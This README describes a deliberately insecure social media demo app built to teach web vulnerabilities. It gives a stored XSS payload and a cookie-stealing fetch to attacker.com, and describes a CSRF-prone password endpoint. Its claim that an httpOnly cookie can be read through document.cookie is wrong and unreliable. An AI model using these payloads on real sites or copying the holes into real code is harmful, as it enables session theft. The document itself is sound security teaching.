# NexusNet — Social Media Security Demo

This is a full-stack social media web application designed for educational demonstrations of common web application vulnerabilities. **Do not use in production!**

## Tech Stack
- **Frontend:** HTML5, CSS3, Vanilla JavaScript
- **Backend:** Node.js + Express.js
- **Database:** MySQL
- **Session:** express-session (MySQL store)
- **Password Hashing:** bcrypt

## Features
- User registration, login, logout
- Posting and commenting (with intentional XSS)
- Profile and bio editing
- Change password (with intentional CSRF)
- Admin panel (user and login log viewing)

## Demonstrated Vulnerabilities

### 1. Stored XSS
- Post and comment content is **not sanitized** and rendered with `innerHTML`.
- **Demo:**
  1. Register/login, create a post with `<script>alert('XSS')</script>`
  2. Reload feed — alert pops up.

### 2. Session Hijacking
- Session cookie is `httpOnly`, but XSS can steal it.
- **Demo:**
  1. Post: `<script>fetch('http://attacker.com?c='+document.cookie)</script>`
  2. Check attacker.com for cookie in logs.

### 3. CSRF (Change Password)
- `/api/user/change-password` has **no CSRF protection**.
- **Demo:**
  1. Login, open an external HTML page that auto-submits a form to this endpoint.
  2. Password is changed without your consent.

### 4. Weak Password / Brute Force
- Login endpoint locks account after 5 failed attempts for 15 minutes.
- **Demo:**
  1. Try logging in with wrong password 5 times.
  2. Account is locked.

## How to Run

1. Install MySQL and create the database:
   - Import `db/schema.sql` into your MySQL server.
2. Install dependencies:
   ```
   npm install
   ```
3. Configure `.env` with your MySQL credentials.
4. Start the server:
   ```
   npm start
   ```
5. Open [http://localhost:3000](http://localhost:3000)

## Educational Purpose Only
This project is intentionally insecure for learning. Do **not** deploy it publicly.
